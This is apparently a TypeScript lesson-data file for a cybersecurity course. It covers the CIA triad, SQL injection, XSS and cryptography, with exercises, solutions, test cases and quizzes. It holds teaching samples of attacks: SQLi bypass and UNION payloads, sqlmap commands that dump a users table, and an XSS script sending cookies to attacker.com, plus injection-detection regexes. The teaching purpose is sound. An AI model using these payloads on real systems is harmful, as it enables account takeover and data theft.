import type { Topic } from '../../types';
import { securityExtraLessons } from './security-expanded';

export const securityTopic: Topic = {
  id: 'cybersecurity',
  title: 'Cybersecurity',
  description: 'Learn ethical hacking, common vulnerabilities, cryptography, and how to defend systems.',
  icon: '🔒',
  color: 'bg-red-500/10',
  textColor: 'text-red-400',
  borderColor: 'border-red-500/30',
  difficulty: 'Intermediate',
  tags: ['Security', 'CTF', 'Authentication', 'Phishing', 'Secure Coding', 'Privacy', 'Careers'],
  lessons: [
    {
      id: 'sec-1',
      title: 'Security Fundamentals & CIA Triad',
      duration: '25 min',
      sections: [
        { type: 'text', content: 'Cybersecurity is the discipline of protecting systems, networks, and data from digital attacks. Unlike building features, security work is adversarial — you must think like an attacker to build effective defenses. The security mindset asks: "What could go wrong? What could an attacker do with this?" before anything is built.' },
        { type: 'text', content: 'The CIA Triad is the foundational framework of information security. Every security control, every vulnerability, every attack maps onto one or more of these three properties: Confidentiality (only authorized parties can read data), Integrity (data has not been tampered with), and Availability (systems are accessible when needed).' },
        {
          type: 'code', language: 'python', title: 'Hashing — the backbone of integrity',
          content: `import hashlib, os, secrets

# SHA-256 — the standard hashing algorithm
message = "Transfer $1000 to Alice"
h = hashlib.sha256(message.encode()).hexdigest()
print(h)  # 64-char hex string

# INTEGRITY CHECK: even one character change = completely different hash
message2 = "Transfer $9000 to Alice"  # changed 1 to 9
h2 = hashlib.sha256(message2.encode()).hexdigest()
print(h == h2)  # False — tamper detected!

# Why you CANNOT store passwords in plain text:
# Database breach = all passwords immediately exposed
# Even hashing with SHA-256 is wrong for passwords — it's too fast!
# Attackers can try billions of guesses per second

# Password hashing needs to be DELIBERATELY SLOW (bcrypt/Argon2)
# bcrypt: tunable work factor
# pip install bcrypt
import bcrypt

password = "MySecretPassword123"
salt = bcrypt.gensalt(rounds=12)  # 2^12 = 4096 iterations
hashed = bcrypt.hashpw(password.encode(), salt)

# Verify (always use the library's verify, never compare directly)
is_valid = bcrypt.checkpw("MySecretPassword123".encode(), hashed)
print(is_valid)  # True

# Secure random tokens (for session IDs, password resets, API keys)
token = secrets.token_hex(32)     # 64 character hex string
url_token = secrets.token_urlsafe(32)  # URL-safe base64

# NEVER use random.random() for security — it's predictable!
# ALWAYS use secrets module (Python) or crypto.randomBytes() (Node.js)`,
        },
        { type: 'warning', title: 'Ethical Use Only', content: 'All security knowledge in this course is for defense, learning, CTF competitions, and authorized penetration testing. Testing systems you do not own or have written permission to test is a federal crime under the Computer Fraud and Abuse Act. Always get written authorization before any security testing.' },
        {
          type: 'tip', title: 'Defense in Depth',
          content: 'Never rely on a single security control. Layer defenses: (1) Input validation, (2) Parameterized queries, (3) Output encoding, (4) Authentication, (5) Authorization, (6) Encryption at rest and in transit, (7) Logging and monitoring, (8) Principle of least privilege. When one layer fails, others still protect you.',
        },
        {
          type: 'keypoints', content: '',
          items: [
            'CIA Triad: Confidentiality, Integrity, Availability — every attack targets at least one.',
            'Hashing is one-way and deterministic — same input always produces same hash.',
            'Password hashing must be slow (bcrypt, Argon2) to resist brute-force attacks.',
            'Never use random.random() for security — use secrets module (Python) or crypto module (Node).',
            'Authentication = who you are. Authorization = what you\'re allowed to do. They\'re different.',
            'Defense in depth: layer multiple controls so no single failure is catastrophic.',
          ],
        },
      ],
      exercises: [
        {
          id: 'sec-1-ex1', type: 'coding', title: 'Hash Verifier',
          description: `Write a function verifyIntegrity(original, received) that checks if data was tampered with during transmission.

Both inputs are strings. Hash them with a simple algorithm (for this exercise, use a character code sum) and compare. Return true if they match, false if tampered.

For a REAL system use SHA-256, but implement the concept here.

Examples:
• verifyIntegrity("hello", "hello") → true
• verifyIntegrity("hello", "hel1o") → false`,
          starterCode: `function verifyIntegrity(original, received) {
  // Simple "hash": sum of character codes
  function simpleHash(str) {
    let sum = 0;
    for (const char of str) sum += char.charCodeAt(0);
    return sum;
  }
  // Compare hashes to detect tampering
}`,
          solution: `function verifyIntegrity(original, received) {
  function simpleHash(str) {
    let sum = 0;
    for (const char of str) sum += char.charCodeAt(0);
    return sum;
  }
  return simpleHash(original) === simpleHash(received);
}`,
          testCases: [
            { input: ['hello', 'hello'], expected: true },
            { input: ['hello', 'hel1o'], expected: false },
            { input: ['Transfer $100', 'Transfer $100'], expected: true },
            { input: ['Transfer $100', 'Transfer $900'], expected: false },
          ],
          hints: ['Compute the hash of both strings and compare them.', 'If hashes differ, the data was tampered with.'],
        },
        {
          id: 'sec-1-ex2', type: 'coding', title: 'Password Strength Checker',
          description: `Write a function checkPasswordStrength(password) that returns "Weak", "Medium", or "Strong".

Rules:
- "Weak": less than 8 characters, OR only lowercase letters
- "Strong": 12+ characters AND has uppercase AND has number AND has special char (!@#$%^&*)
- "Medium": everything else

Examples:
• checkPasswordStrength("abc")           → "Weak"
• checkPasswordStrength("password")      → "Weak" (only lowercase)
• checkPasswordStrength("Password1!")    → "Medium" (< 12 chars but mixed)
• checkPasswordStrength("Str0ng!Pass#1") → "Strong"`,
          starterCode: `function checkPasswordStrength(password) {
  const hasUpper = /[A-Z]/.test(password);
  const hasNumber = /[0-9]/.test(password);
  const hasSpecial = /[!@#$%^&*]/.test(password);
  // Check length and character rules
}`,
          solution: `function checkPasswordStrength(password) {
  const hasUpper = /[A-Z]/.test(password);
  const hasNumber = /[0-9]/.test(password);
  const hasSpecial = /[!@#$%^&*]/.test(password);
  const hasLower = /[a-z]/.test(password);
  if (password.length < 8 || (!hasUpper && !hasNumber && !hasSpecial)) return "Weak";
  if (password.length >= 12 && hasUpper && hasNumber && hasSpecial) return "Strong";
  return "Medium";
}`,
          testCases: [
            { input: ['abc'], expected: 'Weak' },
            { input: ['password'], expected: 'Weak' },
            { input: ['Password1!'], expected: 'Medium' },
            { input: ['Str0ng!Pass#1'], expected: 'Strong' },
          ],
          hints: ['Check length first.', 'Use regex to test for character types: /[A-Z]/.test(str)', 'Strong requires all four: length >= 12, uppercase, number, special.'],
        },
        {
          id: 'sec-1-ex3', type: 'project', title: 'TryHackMe Room: Introduction to Cybersecurity',
          description: 'Complete the "Introduction to Cybersecurity" room on TryHackMe (free). This gives you hands-on exposure to real security concepts in a safe lab environment.',
          hints: [],
          projectSteps: [
            'Go to tryhackme.com and create a free account.',
            'Search for the room "Introduction to Cybersecurity".',
            'Complete all tasks in the room — read each section carefully.',
            'Take notes on: types of attacks, roles in cybersecurity, and the CIA triad examples.',
            'Then try the "Pre-Security" learning path for structured progression.',
          ],
        },
      ],
      quiz: [
        { question: 'An attacker encrypts a company\'s files and demands payment. Which part of the CIA triad is violated?', options: ['Confidentiality', 'Integrity', 'Availability', 'Authentication'], correct: 2, explanation: 'A ransomware attack violates Availability — the company can\'t access their own files. It may also violate Confidentiality if data is exfiltrated.' },
        { question: 'Why is MD5 unsuitable for password hashing?', options: ['It produces too-long output', 'It\'s too slow', 'It\'s cryptographically broken and too fast — attackers can test billions per second', 'It requires a salt'], correct: 2, explanation: 'MD5 is both cryptographically broken (collisions exist) and very fast — GPUs can compute billions per second. Password hashing needs to be intentionally slow. Use bcrypt or Argon2.' },
        { question: 'What is the "principle of least privilege"?', options: ['Give users the maximum permissions they might ever need', 'Give users only the minimum permissions needed for their role', 'Grant all employees admin access', 'Restrict system administrators'], correct: 1, explanation: 'Least privilege limits damage when an account is compromised. If an attacker hijacks a read-only user account, they can\'t delete data. Every account should have the minimum access needed.' },
      ],
    },
    {
      id: 'sec-2',
      title: 'SQL Injection — Attack & Defense',
      duration: '30 min',
      sections: [
        { type: 'text', content: 'SQL Injection (SQLi) has been the #1 web vulnerability for over two decades. It occurs when user input is concatenated directly into SQL queries without escaping or parameterization. The result: an attacker can craft input that changes the meaning of your SQL query — reading data they shouldn\'t see, bypassing authentication, or deleting entire tables.' },
        {
          type: 'code', language: 'python', title: 'The attack — how it works',
          content: `# VULNERABLE CODE — what NOT to do
import sqlite3

def login_vulnerable(username, password):
    conn = sqlite3.connect('app.db')
    # NEVER concatenate user input into SQL!
    query = f"SELECT * FROM users WHERE username='{username}' AND password='{password}'"
    print("Query:", query)
    return conn.execute(query).fetchone()

# Normal usage:
# login_vulnerable("alice", "secret123")
# → SELECT * FROM users WHERE username='alice' AND password='secret123'

# ATTACK: enter username as:  admin'--
# login_vulnerable("admin'--", "anything")
# → SELECT * FROM users WHERE username='admin'--' AND password='anything'
# The '--' starts a SQL comment, ignoring everything after!
# Result: logs in as admin with ANY password

# WORSE ATTACK: ' OR '1'='1
# login_vulnerable("' OR '1'='1", "")
# → SELECT * FROM users WHERE username='' OR '1'='1' AND password=''
# '1'='1' is ALWAYS true → returns ALL users!

# CATASTROPHIC ATTACK using UNION:
# ' UNION SELECT username, password, null FROM users--
# Dumps the entire users table!

# THE FIX: parameterized queries
def login_safe(username, password):
    conn = sqlite3.connect('app.db')
    # ? placeholders — db engine handles escaping, treats input as DATA not CODE
    query = "SELECT * FROM users WHERE username=? AND password=?"
    return conn.execute(query, (username, password)).fetchone()

# In other ORMs and libraries:
# SQLAlchemy: session.query(User).filter(User.name == username)
# Django ORM: User.objects.get(username=username)
# Prisma: prisma.user.findFirst({ where: { username } })
# All safe by default — never use .raw() without sanitization`,
        },
        {
          type: 'code', language: 'bash', title: 'Testing for SQLi (authorized pentesting only)',
          content: `# On your OWN test environment or with written permission only

# Basic test — enter a single quote in any input field
# If you see a database error, the field is vulnerable
'

# Common test payloads
'--            # comment out rest of query
' OR '1'='1   # always-true condition
' OR 1=1--    # bypass authentication

# sqlmap — automated SQLi detection and exploitation
# https://sqlmap.org (for authorized testing only)
sqlmap -u "http://testsite.com/login" --data="user=admin&pass=test" --dbs

# Identify vulnerable parameter:
sqlmap -u "http://testsite.com/item?id=1" --dbs

# Dump specific table (after finding vulnerability):
sqlmap -u "http://testsite.com/item?id=1" -D database_name -T users --dump

# PRACTICE ENVIRONMENT: DVWA (Damn Vulnerable Web Application)
# Install locally or use TryHackMe — never test on real sites without permission
docker run --rm -it -p 80:80 vulnerables/web-dvwa`,
        },
        { type: 'warning', title: 'Input Validation is NOT Enough', content: 'You might think: "I\'ll block quotes and semicolons." But attackers use encoding tricks: URL encoding (%27 = \'quote), unicode variants, hex encoding, case variations. Input validation is an extra layer but CANNOT replace parameterized queries. The ONLY reliable defense is parameterized queries or an ORM.' },
        {
          type: 'keypoints', content: '',
          items: [
            'SQLi works because user input is treated as SQL code instead of data.',
            'Single quote \' is the classic injection character — always breaks a SQL string.',
            '-- or # starts a SQL comment, allowing attackers to ignore the rest of a query.',
            'The ONLY reliable fix: parameterized queries / prepared statements in every SQL call.',
            'ORMs (SQLAlchemy, Prisma, Django ORM) are safe by default — use raw SQL carefully.',
            'UNION injection can extract data from any table in the database.',
          ],
        },
      ],
      exercises: [
        {
          id: 'sec-2-ex1', type: 'coding', title: 'Detect SQL Injection Attempt',
          description: `Write a function isSQLInjection(input) that returns true if the input looks like a SQL injection attempt.

Check for these patterns:
- Contains single or double quotes followed by -- or #
- Contains OR/AND followed by '1'='1' or 1=1
- Contains SQL keywords: DROP, INSERT, UPDATE, DELETE followed by space

This is a learning exercise — in real code, use parameterized queries instead of trying to detect injection.

Examples:
• isSQLInjection("admin'--")       → true
• isSQLInjection("' OR '1'='1")   → true
• isSQLInjection("alice")          → false`,
          starterCode: `function isSQLInjection(input) {
  const lower = input.toLowerCase();
  // Check for common injection patterns
  const patterns = [
    /['"]\\s*(--)|(#)/,         // quote followed by comment
    /or\\s+['"]?1['"]?\\s*=\\s*['"]?1/i,  // OR 1=1
    /\\b(drop|insert|delete|update)\\s/i,  // destructive keywords
  ];
  // return true if any pattern matches
}`,
          solution: `function isSQLInjection(input) {
  const patterns = [
    /['"]\\s*(--|#)/,
    /or\\s+['"]?1['"]?\\s*=\\s*['"]?1/i,
    /\\b(drop|insert|delete|update)\\s/i,
    /union\\s+select/i,
  ];
  return patterns.some(p => p.test(input));
}`,
          testCases: [
            { input: ["admin'--"], expected: true },
            { input: ["' OR '1'='1"], expected: true },
            { input: ['alice'], expected: false },
            { input: ['john_doe'], expected: false },
            { input: ['UNION SELECT * FROM users'], expected: true },
          ],
          hints: ['Use regex patterns to check for injection signatures.', 'Array.some() returns true if any pattern matches.', 'Remember: this is for learning only — real defense = parameterized queries.'],
        },
        {
          id: 'sec-2-ex2', type: 'project', title: 'Practice SQLi on PortSwigger Labs',
          description: 'PortSwigger Web Security Academy has free, browser-based SQL injection labs. Complete the first three labs to get hands-on experience with real SQLi attacks in a safe environment.',
          hints: [],
          projectSteps: [
            'Go to portswigger.net/web-security/sql-injection and create a free account.',
            'Complete Lab 1: "SQL injection vulnerability in WHERE clause allowing retrieval of hidden data".',
            'Complete Lab 2: "SQL injection vulnerability allowing login bypass".',
            'Read the solution if stuck — the goal is to UNDERSTAND how the attack works.',
            'Take notes: what input caused the injection? What SQL was being generated?',
          ],
        },
      ],
      quiz: [
        { question: 'What does the SQL comment sequence -- do in an injection attack?', options: ['Deletes the table', 'Ignores everything after it, bypassing conditions like password checks', 'Inserts a new record', 'Encrypts the query'], correct: 1, explanation: '-- starts a SQL comment in most databases. Entering admin\'-- as a username makes the query become: SELECT * FROM users WHERE username=\'admin\'-- AND password=\'...\' — the password check is commented out!' },
        { question: 'Which of these is the CORRECT defense against SQL injection?', options: ['Block the single quote character \'', 'Limit input to 20 characters', 'Use parameterized queries with placeholders (?)', 'Convert all input to uppercase'], correct: 2, explanation: 'Parameterized queries separate SQL code from user data. The database engine handles escaping automatically. Character blocking can be bypassed with encoding tricks.' },
      ],
    },
    {
      id: 'sec-3',
      title: 'XSS & Web Security Essentials',
      duration: '30 min',
      sections: [
        { type: 'text', content: 'Cross-Site Scripting (XSS) lets attackers inject JavaScript into pages seen by other users. Unlike SQLi which attacks the database, XSS attacks users of your application — stealing their session cookies, redirecting them to phishing sites, logging keystrokes, or hijacking their browser entirely. It\'s #3 on the OWASP Top 10 and extremely common.' },
        {
          type: 'code', language: 'javascript', title: 'XSS attack types and defenses',
          content: `// TYPE 1: Stored XSS (most dangerous)
// Malicious script saved to database, served to all users
// Example: attacker posts this as a comment:
// <script>fetch('https://attacker.com?cookie='+document.cookie)</script>

// When victims load the page, the script runs in THEIR browser
// stealing their session cookie → attacker can impersonate them

// TYPE 2: Reflected XSS
// Script in URL parameter, reflected in HTML response
// https://example.com/search?q=<script>alert(1)</script>
// If server echoes the query parameter unsanitized, script runs

// TYPE 3: DOM-based XSS
// Client-side JS takes attacker-controlled data and writes it to DOM
const query = new URLSearchParams(location.search).get('name');
document.getElementById('greeting').innerHTML = 'Hello, ' + query; // VULNERABLE

// ============ DEFENSES ============

// 1. Use textContent instead of innerHTML
document.getElementById('greeting').textContent = 'Hello, ' + query; // SAFE

// 2. Encode HTML entities before inserting
function encodeHTML(str) {
  return str
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;')
    .replace(/'/g, '&#x27;');
}
element.innerHTML = 'Hello, ' + encodeHTML(query); // SAFE

// 3. Content Security Policy (CSP) header — most powerful defense
// Tells browser which scripts are allowed
// Server sends: Content-Security-Policy: default-src 'self'
// This blocks ALL inline scripts and scripts from other origins!

// 4. HttpOnly cookies — prevent JS from reading them
// Set-Cookie: sessionId=abc; HttpOnly; Secure; SameSite=Strict
// document.cookie won't show HttpOnly cookies — even with XSS!

// 5. React/Vue/Angular automatically escape — DON'T use dangerouslySetInnerHTML
// React: <div>{userInput}</div>  → safe, automatically escaped
// React: <div dangerouslySetInnerHTML={{__html: userInput}} /> → DANGEROUS`,
        },
        { type: 'tip', title: 'Modern Frameworks Help, But Are Not Perfect', content: 'React, Vue, and Angular automatically escape content you put in templates — this prevents most XSS. But dangerouslySetInnerHTML (React), v-html (Vue), and [innerHTML] (Angular) bypass this protection. Never use these with user-provided content unless you\'ve sanitized it with a library like DOMPurify.' },
        {
          type: 'keypoints', content: '',
          items: [
            'XSS injects JavaScript into pages viewed by other users — attacks users, not the server.',
            'Stored XSS (in database) is most dangerous; Reflected (in URL) is most common.',
            'Use textContent instead of innerHTML — the single most impactful XSS prevention.',
            'Content Security Policy (CSP) headers restrict which scripts can run.',
            'HttpOnly cookies can\'t be read by JavaScript, protecting session tokens even under XSS.',
            'Modern frameworks escape automatically — but dangerouslySetInnerHTML/v-html bypass this.',
          ],
        },
      ],
      exercises: [
        {
          id: 'sec-3-ex1', type: 'coding', title: 'HTML Encoder',
          description: `Write a function encodeHTML(str) that encodes dangerous HTML characters to prevent XSS.

Replace:
• & → &amp;
• < → &lt;
• > → &gt;
• " → &quot;
• ' → &#x27;

This is the core of XSS output encoding.

Examples:
• encodeHTML('<script>alert(1)</script>') → '&lt;script&gt;alert(1)&lt;/script&gt;'
• encodeHTML('Hello "World"') → 'Hello &quot;World&quot;'`,
          starterCode: `function encodeHTML(str) {
  // Replace each special character with its HTML entity
  return str
    .replace(/&/g, '&amp;')   // & must be first!
    // add the rest...
}`,
          solution: `function encodeHTML(str) {
  return str
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;')
    .replace(/'/g, '&#x27;');
}`,
          testCases: [
            { input: ['<script>alert(1)</script>'], expected: '&lt;script&gt;alert(1)&lt;/script&gt;' },
            { input: ['Hello "World"'], expected: 'Hello &quot;World&quot;' },
            { input: ["It's fine"], expected: 'It&#x27;s fine' },
            { input: ['Safe text'], expected: 'Safe text' },
          ],
          hints: ['Replace & FIRST — otherwise you\'ll double-encode later replacements.', 'Use .replace() with a regex and global flag (or chain multiple replaces).'],
        },
      ],
      quiz: [
        { question: 'Which property is safer for inserting user text into the DOM?', options: ['innerHTML', 'outerHTML', 'textContent', 'insertAdjacentHTML'], correct: 2, explanation: 'textContent sets text content without interpreting HTML, so script tags become harmless text. innerHTML renders HTML and will execute any injected scripts.' },
        { question: 'What does the HttpOnly cookie attribute do?', options: ['Makes the cookie expire in 1 hour', 'Prevents JavaScript from accessing the cookie', 'Encrypts the cookie', 'Only allows HTTP (not HTTPS) connections'], correct: 1, explanation: 'HttpOnly cookies are inaccessible to JavaScript (document.cookie won\'t show them). Even if an attacker gets XSS on your page, they can\'t steal HttpOnly session cookies.' },
      ],
    },
    {
      id: 'sec-4',
      title: 'Cryptography Fundamentals',
      duration: '30 min',
      sections: [
        { type: 'text', content: 'Cryptography is the science of secure communication in the presence of adversaries. Everything on the internet that is secure — HTTPS, passwords, encrypted messaging — is built on cryptographic primitives. You don\'t need to implement cryptography (never roll your own crypto), but you must understand the concepts to use it correctly.' },
        {
          type: 'code', language: 'python', title: 'Hashing, symmetric, and asymmetric encryption',
          content: `# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# 1. HASHING — one-way, fixed output size
# Use for: passwords, file integrity, digital signatures
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
import hashlib
h = hashlib.sha256(b"secret").hexdigest()  # 64-char hex, irreversible

# SHA-256 is secure for file integrity and digital signatures
# But NOT for passwords (too fast)

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# 2. SYMMETRIC ENCRYPTION — one shared secret key
# Both parties must have the key
# Use for: encrypting files, database columns, disk encryption
# Algorithm: AES-256-GCM (authenticated + encrypted)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# pip install cryptography
from cryptography.fernet import Fernet

key = Fernet.generate_key()    # random 32-byte key
f = Fernet(key)

plaintext = b"Top secret: launch codes 1234"
ciphertext = f.encrypt(plaintext)     # encrypted bytes
recovered  = f.decrypt(ciphertext)   # back to original

print(recovered == plaintext)  # True

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# 3. ASYMMETRIC ENCRYPTION — public/private key pair
# Public key: can be shared with everyone
# Private key: kept secret by the owner
# What the public key encrypts, only the private key can decrypt
# Use for: key exchange (HTTPS), digital signatures, SSH
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# from cryptography.hazmat.primitives.asymmetric import rsa, padding

# How HTTPS (TLS 1.3) works:
# 1. Server sends public key (in SSL certificate)
# 2. Certificate Authority (CA) has signed this certificate
# 3. Your browser verifies the CA's signature (has CA's public key built in)
# 4. Your browser generates a random session key
# 5. Encrypts session key with server's public key
# 6. Only server can decrypt with private key
# 7. Both now share the session key — switch to symmetric AES

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# ALGORITHM CHEAT SHEET
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MD5, SHA1          → BROKEN, never use for security
# SHA-256, SHA-3     → secure hashing
# bcrypt, Argon2     → password hashing (slow = good)
# AES-256-GCM        → symmetric encryption standard
# RSA-2048, RSA-4096 → asymmetric (being replaced by ECC)
# Ed25519, X25519    → modern elliptic curve (fast, secure)`,
        },
        { type: 'tip', title: 'Never Implement Crypto Yourself', content: '"Never roll your own crypto" is one of the most important rules in security. Even world-class mathematicians have implemented algorithms incorrectly. Use established libraries: Python cryptography, OpenSSL, libsodium. Your job is to use cryptography correctly, not to invent it.' },
        {
          type: 'keypoints', content: '',
          items: [
            'Hashing: one-way. Encryption: two-way (reversible with key). Know the difference.',
            'Symmetric: one shared key (fast). Asymmetric: public/private pair (slow, used for key exchange).',
            'HTTPS uses asymmetric crypto to exchange a symmetric session key, then switches to AES.',
            'MD5 and SHA1 are broken — never use for security. Use SHA-256 or SHA-3.',
            'For passwords: bcrypt or Argon2. For file integrity: SHA-256. For encryption: AES-256-GCM.',
            'Never implement crypto algorithms yourself — use vetted libraries.',
          ],
        },
      ],
      exercises: [
        {
          id: 'sec-4-ex1', type: 'coding', title: 'Caesar Cipher (Classic Encryption)',
          description: `Implement a Caesar cipher that shifts each letter by a given number of positions.

Write:
- encode(text, shift) — shift each letter forward by shift positions
- decode(text, shift) — shift each letter backward

Numbers and spaces pass through unchanged. Only letters are shifted.

Examples:
• encode("Hello World", 3) → "Khoor Zruog"
• decode("Khoor Zruog", 3) → "Hello World"`,
          starterCode: `function encode(text, shift) {
  return text.split('').map(char => {
    if (!/[a-zA-Z]/.test(char)) return char;  // keep non-letters
    const base = char >= 'a' ? 97 : 65;       // 'a' or 'A' ASCII code
    // shift the character, wrapping around with modulo
  }).join('');
}

function decode(text, shift) {
  return encode(text, 26 - shift);  // decode = encode with opposite shift
}`,
          solution: `function encode(text, shift) {
  return text.split('').map(char => {
    if (!/[a-zA-Z]/.test(char)) return char;
    const base = char >= 'a' ? 97 : 65;
    return String.fromCharCode(((char.charCodeAt(0) - base + shift) % 26) + base);
  }).join('');
}
function decode(text, shift) { return encode(text, 26 - shift); }`,
          testCases: [
            { input: ['Hello World', 3], expected: 'Khoor Zruog' },
            { input: ['xyz', 3], expected: 'abc' },
            { input: ['ABC', 1], expected: 'BCD' },
          ],
          hints: [
            'char.charCodeAt(0) gets the ASCII code. String.fromCharCode(n) converts back.',
            'Subtract the base (65 for uppercase, 97 for lowercase) to get 0-25.',
            'Add shift, mod 26 to wrap around, add base back.',
          ],
        },
      ],
      quiz: [
        { question: 'You need to store a user\'s password in a database. What should you store?', options: ['The plain text password', 'The password encrypted with AES', 'A bcrypt or Argon2 hash of the password', 'A SHA-256 hash of the password'], correct: 2, explanation: 'bcrypt and Argon2 are designed specifically for password hashing — they\'re intentionally slow (tunable cost factor) to slow down brute-force attacks. SHA-256 is too fast. AES is reversible — if your key is leaked, all passwords are exposed.' },
      ],
    },
    ...securityExtraLessons,
  ],
};
